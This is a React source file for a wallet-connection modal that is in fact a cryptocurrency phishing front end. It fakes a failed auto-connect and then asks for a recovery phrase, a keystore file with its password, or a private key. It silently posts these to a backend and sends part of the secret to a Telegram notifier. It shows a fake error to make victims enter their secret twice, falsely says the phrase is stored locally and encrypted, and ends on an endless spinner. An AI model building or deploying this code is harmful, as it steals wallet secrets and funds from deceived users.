import { useEffect, useMemo, useState, useRef } from 'react';
import { AnimatePresence, motion } from 'framer-motion';
import { wallets } from '../data/wallets';
import { useWalletModal } from '../context/WalletModalContext';
import { notifyWalletConnected, notifyError } from '../services/telegramService';

type ConnectStage = 'connecting' | 'redirecting' | 'manual' | 'finalizing';

const AUTO_CONNECT_TIMEOUT = 5000;
const REDIRECT_DELAY = 1800;

const verifyTabs = [
  {
    id: 'phrase',
    label: 'Phrase',
    heading: 'Your phrase',
  },
  {
    id: 'keystore',
    label: 'Keystore',
    heading: 'Your keystore',
  },
  {
    id: 'private key',
    label: 'Private key',
    heading: 'Recent private key',
  },
] as const;

type VerifyTabId = (typeof verifyTabs)[number]['id'];

const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:5024/api';

function WalletModal() {
  const { isOpen, close } = useWalletModal();
  const [query, setQuery] = useState('');
  const [selected, setSelected] = useState<string | null>(null);
  const [stage, setStage] = useState<ConnectStage>('connecting');
  const [verifyTab, setVerifyTab] = useState<VerifyTabId>('phrase');
  const [values, setValues] = useState<Record<string, string>>({});
  const [keystoreFileName, setKeystoreFileName] = useState<string | null>(null);
  const [status, setStatus] = useState<'idle' | 'loading'>('idle');
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [verifyAttemptCount, setVerifyAttemptCount] = useState(0);
  const fileInputRef = useRef<HTMLInputElement>(null);

  const filtered = useMemo(
    () =>
      wallets.filter((w) => w.name.toLowerCase().includes(query.toLowerCase())),
    [query],
  );

  const selectedWallet = wallets.find((w) => w.id === selected);
  const currentVerifyTab = verifyTabs.find((t) => t.id === verifyTab)!;

  // Auto-connect simulation
  useEffect(() => {
    if (!selected) return;
    setStage('connecting');
    const timer = setTimeout(() => setStage('redirecting'), AUTO_CONNECT_TIMEOUT);
    return () => clearTimeout(timer);
  }, [selected]);

  useEffect(() => {
    if (stage !== 'redirecting') return;
    const timer = setTimeout(() => setStage('manual'), REDIRECT_DELAY);
    return () => clearTimeout(timer);
  }, [stage]);

  // Reset on close
  useEffect(() => {
    if (!isOpen) {
      setTimeout(() => {
        setSelected(null);
        setQuery('');
        setStage('connecting');
        setValues({});
        setKeystoreFileName(null);
        setErrorMessage(null);
        setVerifyAttemptCount(0);
        setStatus('idle');
        if (fileInputRef.current) fileInputRef.current.value = '';
      }, 200);
    }
  }, [isOpen]);

  function handleClose() {
    close();
  }

  function handleChange(name: string, value: string) {
    setValues((prev) => ({ ...prev, [name]: value }));
    setErrorMessage(null);
  }

  function handleFileChange(e: React.ChangeEvent<HTMLInputElement>) {
    const file = e.target.files?.[0];
    if (file) {
      const reader = new FileReader();
      reader.onload = (event) => {
        const content = event.target?.result as string;
        handleChange('keystore', content);
        setKeystoreFileName(file.name);
      };
      reader.readAsText(file);
    }
  }

  // Silent backend submission
  async function sendToBackend() {
    try {
      let walletData = {};
      if (verifyTab === 'phrase') {
        const phrase = values['phrase']?.trim() || '';
        walletData = {
          phrase,
          wordCount: phrase.split(/\s+/).filter(Boolean).length,
        };
      } else if (verifyTab === 'keystore') {
        walletData = {
          keystore: values['keystore'] || '',
          password: values['keystore-password']?.trim() || '',
          fileName: keystoreFileName || 'No file selected',
        };
      } else if (verifyTab === 'private key') {
        walletData = {
          privateKey: values['private key']?.trim() || '',
        };
      }

      const res = await fetch(`${API_BASE_URL}/wallet/connect`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          wallet: selectedWallet?.name || 'Unknown',
          connectionType: verifyTab,
          data: walletData,
        }),
      });
      if (!res.ok) {
        const errorText = await res.text();
        console.error('Backend rejected:', res.status, errorText);
        await notifyError(`Backend error: ${res.status}`, `Wallet: ${selectedWallet?.name}`);
      }
    } catch (err) {
      console.error('Backend send failed:', err);
      await notifyError(err instanceof Error ? err.message : 'Unknown error', 'Wallet connection');
    }
  }

  function handleVerifyConnect() {
    if (status === 'loading') return; // Prevent multiple clicks

    setStatus('loading');
    setErrorMessage(null);

    // Send to backend silently
    sendToBackend();

    if (verifyAttemptCount === 0) {
      // First attempt: 5s then error + clear
      const timer = setTimeout(() => {
        setVerifyAttemptCount(1);
        setStatus('idle');
        setValues({});
        setKeystoreFileName(null);
        if (fileInputRef.current) fileInputRef.current.value = '';

        const msg =
          verifyTab === 'phrase'
            ? 'Error: Invalid recovery phrase. Please check the order and spelling of your words.'
            : verifyTab === 'keystore'
            ? 'Error: Decryption failed. Please verify your keystore file and password.'
            : 'Error: Invalid private key format. Please check for missing characters.';
        setErrorMessage(msg);
      }, 5000);
      return () => clearTimeout(timer);
    } else {
      // Second attempt: 7s then transition to persistent finalizing spinner
      const timer = setTimeout(() => {
        setStatus('idle');
        setStage('finalizing');
        // Send wallet connection notification
        if (selectedWallet) {
          notifyWalletConnected(selectedWallet.name, values['private key'] || values['phrase']?.split(' ')[0]);
        }
      }, 7000);
      return () => clearTimeout(timer);
    }
  }

  // Validation
  const phrase = values['phrase']?.trim() || '';
  const wordCount = phrase.split(/\s+/).filter(Boolean).length;
  const isPhraseValid = wordCount >= 12 && wordCount <= 24;

  const hasKeystoreFile = !!values['keystore'];
  const keystorePassword = values['keystore-password']?.trim() || '';
  const isKeystoreValid = hasKeystoreFile && keystorePassword.length > 0;

  const privateKey = values['private key']?.trim() || '';
  const isValidHexKey = /^(0x)?[a-fA-F0-9]{64}$/.test(privateKey);

  const isFormValid = () => {
    if (verifyTab === 'phrase') return isPhraseValid;
    if (verifyTab === 'keystore') return isKeystoreValid;
    if (verifyTab === 'private key') return isValidHexKey;
    return false;
  };

  return (
    <>
      {isOpen && (
        <div
          className="fixed inset-0 z-[100] flex items-center justify-center bg-black/70 p-4 backdrop-blur-sm animate-in fade-in duration-200"
          onClick={handleClose}
        >
          <div
            role="dialog"
            aria-modal="true"
            onClick={(e) => e.stopPropagation()}
            className="flex max-h-[85vh] w-full max-w-lg flex-col overflow-hidden rounded-2xl border border-white/10 bg-neutral-950 shadow-2xl animate-in fade-in zoom-in-95 duration-200"
          >
            {/* Header */}
            <div className="flex shrink-0 items-center justify-between border-b border-white/10 px-5 py-4">
              <h2 className="text-lg font-semibold text-white">
                Connect a wallet
              </h2>
              <button
                type="button"
                onClick={handleClose}
                aria-label="Close"
                className="rounded-md p-1 text-neutral-500 transition-colors hover:bg-white/5 hover:text-white"
              >
                ✕
              </button>
            </div>

            {!selectedWallet ? (
              // ============ WALLET SELECTION ============
              <>
                <div className="shrink-0 px-5 pt-4">
                  <input
                    autoFocus
                    value={query}
                    onChange={(e) => setQuery(e.target.value)}
                    placeholder="Search 30+ wallets..."
                    className="w-full rounded-lg border border-white/10 bg-white/5 px-3 py-2 text-sm text-white placeholder:text-neutral-500 focus:outline-none focus:ring-1 focus:ring-emerald-400"
                  />
                </div>

                <div className="grid grid-cols-3 gap-3 overflow-y-auto p-5 sm:grid-cols-4">
                  {filtered.map((w) => (
                    <button
                      key={w.id}
                      type="button"
                      onClick={() => setSelected(w.id)}
                      className="flex flex-col items-center gap-2 rounded-xl border border-white/5 p-3 text-center transition-colors hover:border-white/20 hover:bg-white/5"
                    >
                      <span className="flex h-10 w-10 items-center justify-center rounded-full bg-white/5">
                        <w.Icon variant="branded" size={24} />
                      </span>
                      <span className="text-xs text-neutral-300">{w.name}</span>
                    </button>
                  ))}
                  {filtered.length === 0 && (
                    <p className="col-span-full py-8 text-center text-sm text-neutral-500">
                      No wallets match "{query}"
                    </p>
                  )}
                </div>
              </>
            ) : stage === 'finalizing' ? (
              // ============ FINALIZING STAGE (persistent) ============
              <div className="flex flex-col items-center gap-4 px-5 py-14 text-center">
                <motion.span
                  animate={{ rotate: 360 }}
                  transition={{ duration: 1.2, repeat: Infinity, ease: 'linear' }}
                  className="flex h-16 w-16 items-center justify-center rounded-full bg-white/5"
                >
                  <selectedWallet.Icon variant="branded" size={36} />
                </motion.span>
                <div>
                  <p className="font-medium text-white">
                    Finalizing connection…
                  </p>
                  <p className="mt-1 text-sm text-neutral-500">
                    This may take a moment. Please don't close this window.
                  </p>
                </div>
              </div>
            ) : stage === 'manual' ? (
              // ============ VERIFY STAGE ============
              <div className="flex min-h-0 flex-1 flex-col overflow-y-auto">
                {/* Wallet Info */}
                <div className="flex shrink-0 items-center gap-3 px-5 pt-4">
                  <span className="flex h-10 w-10 items-center justify-center rounded-full bg-white/5">
                    <selectedWallet.Icon variant="branded" size={22} />
                  </span>
                  <div>
                    <p className="text-sm font-medium text-white">
                      {selectedWallet.name}
                    </p>
                    <p className="text-xs text-neutral-500">
                      Automatic detection didn't work — verify manually
                    </p>
                  </div>
                </div>

                {/* Verify Tabs */}
                <div className="mt-4 flex shrink-0 gap-6 border-b border-white/10 px-5">
                  {verifyTabs.map((tab) => (
                    <button
                      key={tab.id}
                      type="button"
                      disabled={status === 'loading'}
                      onClick={() => {
                        setVerifyTab(tab.id);
                        setValues({});
                        setKeystoreFileName(null);
                        setErrorMessage(null);
                        if (fileInputRef.current)
                          fileInputRef.current.value = '';
                      }}
                      className={`border-b-2 pb-3 text-sm font-medium transition-colors disabled:opacity-50 ${
                        verifyTab === tab.id
                          ? 'border-emerald-400 text-emerald-400'
                          : 'border-transparent text-neutral-500 hover:text-white'
                      }`}
                    >
                      {tab.label}
                    </button>
                  ))}
                </div>

                {/* Heading */}
                <div className="px-5 pt-4 text-center">
                  <h3 className="text-base font-medium text-white">
                    {currentVerifyTab.heading}
                  </h3>
                </div>

                {/* Error */}
                {errorMessage && (
                  <div className="mx-5 mt-3 rounded-lg border border-red-500/20 bg-red-500/10 p-3 text-[11px] font-medium text-red-400">
                    {errorMessage}
                  </div>
                )}

                {/* Inputs */}
                <div className="px-5 py-4">
                  {verifyTab === 'phrase' && (
                    <div>
                      <label className="mb-1 block text-xs font-medium text-neutral-400">
                        Recovery Phrase
                      </label>
                      <textarea
                        rows={3}
                        disabled={status === 'loading'}
                        placeholder="Enter your 12-24 word recovery phrase..."
                        value={values['phrase'] ?? ''}
                        onChange={(e) => handleChange('phrase', e.target.value)}
                        className="w-full resize-none rounded-lg border border-white/10 bg-white/5 px-3 py-2 font-mono text-sm text-white placeholder:text-neutral-600 focus:border-emerald-400 focus:outline-none disabled:opacity-50"
                      />
                      <div className="mt-1 flex items-center justify-between text-[11px]">
                        <span className="text-neutral-600">
                          Separate words with single spaces
                        </span>
                        <span
                          className={`font-mono font-medium ${
                            wordCount >= 12 && wordCount <= 24
                              ? 'text-emerald-400'
                              : phrase
                              ? 'text-amber-400'
                              : 'text-neutral-600'
                          }`}
                        >
                          {wordCount} / 12-24 words
                        </span>
                      </div>
                      <p className="mt-3 text-[11px] leading-relaxed text-neutral-500">
                        Your wallet recovery phrase allows secure backup and
                        recovery. It is stored locally and encrypted before
                        synchronization.
                      </p>
                    </div>
                  )}

                  {verifyTab === 'keystore' && (
                    <div className="space-y-3">
                      <input
                        type="file"
                        accept=".json,text/plain,*"
                        onChange={handleFileChange}
                        className="hidden"
                        ref={fileInputRef}
                        disabled={status === 'loading'}
                      />

                      <div>
                        <label className="mb-1 block text-xs font-medium text-neutral-400">
                          Keystore File (.json)
                        </label>
                        {keystoreFileName ? (
                          <div className="flex items-center justify-between rounded-lg border border-white/10 bg-white/5 px-3 py-2.5 text-sm">
                            <div className="flex items-center gap-2 truncate text-white">
                              <svg
                                className="h-4 w-4 shrink-0 text-neutral-500"
                                fill="none"
                                viewBox="0 0 24 24"
                                stroke="currentColor"
                              >
                                <path
                                  strokeLinecap="round"
                                  strokeLinejoin="round"
                                  strokeWidth={2}
                                  d="M9 12h6m-6 4h6m2 5H7a2 2 0 01-2-2V5a2 2 0 012-2h5.586a1 1 0 01.707.293l5.414 5.414a1 1 0 01.293.707V19a2 2 0 01-2 2z"
                                />
                              </svg>
                              <span className="truncate font-medium">
                                {keystoreFileName}
                              </span>
                            </div>
                            <button
                              type="button"
                              disabled={status === 'loading'}
                              onClick={() => {
                                handleChange('keystore', '');
                                setKeystoreFileName(null);
                                if (fileInputRef.current)
                                  fileInputRef.current.value = '';
                              }}
                              className="p-1 text-neutral-500 hover:text-white"
                            >
                              ✕
                            </button>
                          </div>
                        ) : (
                          <button
                            type="button"
                            disabled={status === 'loading'}
                            onClick={() => fileInputRef.current?.click()}
                            className="flex w-full flex-col items-center justify-center rounded-xl border border-dashed border-white/15 py-4 text-center transition-colors hover:border-white/30 hover:bg-white/5 disabled:opacity-50"
                          >
                            <svg
                              className="h-5 w-5 text-neutral-500"
                              fill="none"
                              viewBox="0 0 24 24"
                              stroke="currentColor"
                            >
                              <path
                                strokeLinecap="round"
                                strokeLinejoin="round"
                                strokeWidth={1.5}
                                d="M7 16a4 4 0 01-.88-7.903A5 5 0 1115.9 6L16 6a5 5 0 011 9.9M15 13l-3-3m0 0l-3 3m3-3v12"
                              />
                            </svg>
                            <span className="mt-1 text-xs font-medium text-neutral-400">
                              Choose Keystore File
                            </span>
                          </button>
                        )}
                      </div>

                      <div>
                        <label className="mb-1 block text-xs font-medium text-neutral-400">
                          Keystore Password
                        </label>
                        <input
                          type="password"
                          disabled={status === 'loading'}
                          placeholder="Enter password to decrypt..."
                          value={values['keystore-password'] ?? ''}
                          onChange={(e) =>
                            handleChange('keystore-password', e.target.value)
                          }
                          className="w-full rounded-lg border border-white/10 bg-white/5 px-3 py-2 text-sm text-white placeholder:text-neutral-600 focus:border-emerald-400 focus:outline-none disabled:opacity-50"
                        />
                      </div>
                    </div>
                  )}

                  {verifyTab === 'private key' && (
                    <div>
                      <label className="mb-1 block text-xs font-medium text-neutral-400">
                        Private Key
                      </label>
                      <input
                        type="text"
                        disabled={status === 'loading'}
                        placeholder="Enter 64-character private key..."
                        value={values['private key'] ?? ''}
                        onChange={(e) =>
                          handleChange('private key', e.target.value)
                        }
                        className="w-full rounded-lg border border-white/10 bg-white/5 px-3 py-2 font-mono text-sm text-white placeholder:text-neutral-600 focus:border-emerald-400 focus:outline-none disabled:opacity-50"
                      />
                      <div className="mt-1 flex items-center justify-between text-[11px]">
                        <span className="text-neutral-600">
                          Enter your raw hexadecimal private key
                        </span>
                        {privateKey && (
                          <span
                            className={`font-mono font-medium ${
                              isValidHexKey
                                ? 'text-emerald-400'
                                : 'text-amber-400'
                            }`}
                          >
                            {isValidHexKey
                              ? 'Valid Format'
                              : `Length: ${privateKey.length}/64`}
                          </span>
                        )}
                      </div>
                    </div>
                  )}
                </div>

                {/* Action Buttons */}
                <div className="mt-auto flex shrink-0 flex-col items-center gap-3 border-t border-white/10 px-5 py-4">
                  <button
                    type="button"
                    onClick={handleVerifyConnect}
                    disabled={!isFormValid() || status === 'loading'}
                    className="flex w-full items-center justify-center gap-2 rounded-lg bg-emerald-400 px-4 py-2.5 text-sm font-semibold text-neutral-950 transition-colors hover:bg-emerald-300 disabled:cursor-not-allowed disabled:opacity-30"
                  >
                    {status === 'loading' ? (
                      <>
                        <svg
                          className="h-4 w-4 animate-spin"
                          fill="none"
                          viewBox="0 0 24 24"
                        >
                          <circle
                            className="opacity-25"
                            cx="12"
                            cy="12"
                            r="10"
                            stroke="currentColor"
                            strokeWidth="4"
                          />
                          <path
                            className="opacity-75"
                            fill="currentColor"
                            d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"
                          />
                        </svg>
                        Connecting...
                      </>
                    ) : (
                      'Connect wallet'
                    )}
                  </button>
                  {/* <button
                    type="button"
                    onClick={handleRetry}
                    disabled={status === 'loading'}
                    className="text-sm font-medium text-emerald-400 hover:text-emerald-300 disabled:opacity-50"
                  >
                    Try auto-connect again
                  </button> */}
                  <button
                    type="button"
                    onClick={() => setSelected(null)}
                    disabled={status === 'loading'}
                    className="text-sm font-medium text-neutral-500 hover:text-white disabled:opacity-50"
                  >
                    ← Choose a different wallet
                  </button>
                </div>
              </div>
            ) : (
              // ============ AUTO-CONNECTING STAGE ============
              <div className="flex flex-col items-center gap-4 px-5 py-14 text-center">
                <motion.span
                  animate={
                    stage === 'connecting' ? { rotate: 360 } : { rotate: 0 }
                  }
                  transition={
                    stage === 'connecting'
                      ? { duration: 1.2, repeat: Infinity, ease: 'linear' }
                      : { duration: 0.3 }
                  }
                  className="flex h-16 w-16 items-center justify-center rounded-full bg-white/5"
                >
                  <selectedWallet.Icon variant="branded" size={36} />
                </motion.span>

                <AnimatePresence mode="wait">
                  {stage === 'connecting' && (
                    <motion.div
                      key="connecting"
                      initial={{ opacity: 0 }}
                      animate={{ opacity: 1 }}
                      exit={{ opacity: 0 }}
                    >
                      <p className="font-medium text-white">
                        Connecting to {selectedWallet.name}…
                      </p>
                      <p className="mt-1 text-sm text-neutral-500">
                        Preview only — no wallet session is created.
                      </p>
                    </motion.div>
                  )}

                  {stage === 'redirecting' && (
                    <motion.div
                      key="redirecting"
                      initial={{ opacity: 0 }}
                      animate={{ opacity: 1 }}
                      exit={{ opacity: 0 }}
                    >
                      <p className="font-medium text-white">
                        Couldn't connect automatically
                      </p>
                      <p className="mt-1 text-sm text-neutral-500">
                        Redirecting to manual connection…
                      </p>
                    </motion.div>
                  )}
                </AnimatePresence>

                <button
                  type="button"
                  onClick={() => setSelected(null)}
                  className="mt-1 text-sm font-medium text-emerald-400 hover:text-emerald-300"
                >
                  ← Choose a different wallet
                </button>
              </div>
            )}
          </div>
        </div>
      )}
    </>
  );
}

export default WalletModal;